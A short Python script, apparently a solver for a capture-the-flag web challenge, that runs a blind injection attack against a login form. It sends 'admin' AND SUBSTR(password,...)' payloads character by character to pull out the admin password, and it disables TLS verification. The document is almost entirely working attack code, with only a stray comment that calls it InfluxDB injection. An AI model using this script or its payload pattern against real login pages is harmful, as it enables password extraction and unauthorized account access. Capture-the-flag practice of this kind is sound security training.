import requests
import string

# Target URL
url = "https://database.chals.nitectf25.live/"

# Headers to match the original request
headers = {
    'Sec-Ch-Ua': '"Chromium";v="141", "Not?A_Brand";v="8"',
    'Sec-Ch-Ua-Mobile': '?0',
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36',
    'Sec-Ch-Ua-Platform': '"Linux"',
    'Accept-Language': 'en-US,en;q=0.9',
    'Accept': 'application/json',
    'Origin': 'https://database.chals.nitectf25.live',
    'Sec-Fetch-Site': 'same-origin',
    'Sec-Fetch-Mode': 'cors',
    'Sec-Fetch-Dest': 'empty',
    'Referer': 'https://database.chals.nitectf25.live/',
    'Accept-Encoding': 'gzip, deflate, br',
    'Priority': 'u=1, i'
}

# Extract data character by character
extracted_data = ""
position = 1

while True:
    found_char = False
    for char in string.printable:
        if char in ['*', '+', '.', '?', '|', '"', '\\', '\n', '\r']:
            continue
            
        # InfluxDB injection payload to extract character at position
        payload_username = f"admin' AND SUBSTR(password,{position},1)='{char}' --"
        
        # Form data
        data = {
            'username': payload_username,
            'password': '123'
        }
        
        print(f"Trying: {payload_username}")
        try:
            response = requests.post(url, data=data, headers=headers, verify=False, allow_redirects=False)
            
            print(f"Status: {response.status_code}")
            print(f"Response preview: {response.text[:100]}")
            
            # Adjust this condition based on the actual success indicator
            if "success" in response.text.lower() or response.status_code == 200:
                extracted_data += char
                print(f"Found character! Current extracted data: {extracted_data}")
                position += 1
                found_char = True
                break
        except Exception as e:
            print(f"Error: {e}")
            
    if not found_char:
        print("No more characters found or extraction complete.")
        print(f"Final extracted data: {extracted_data}")
        break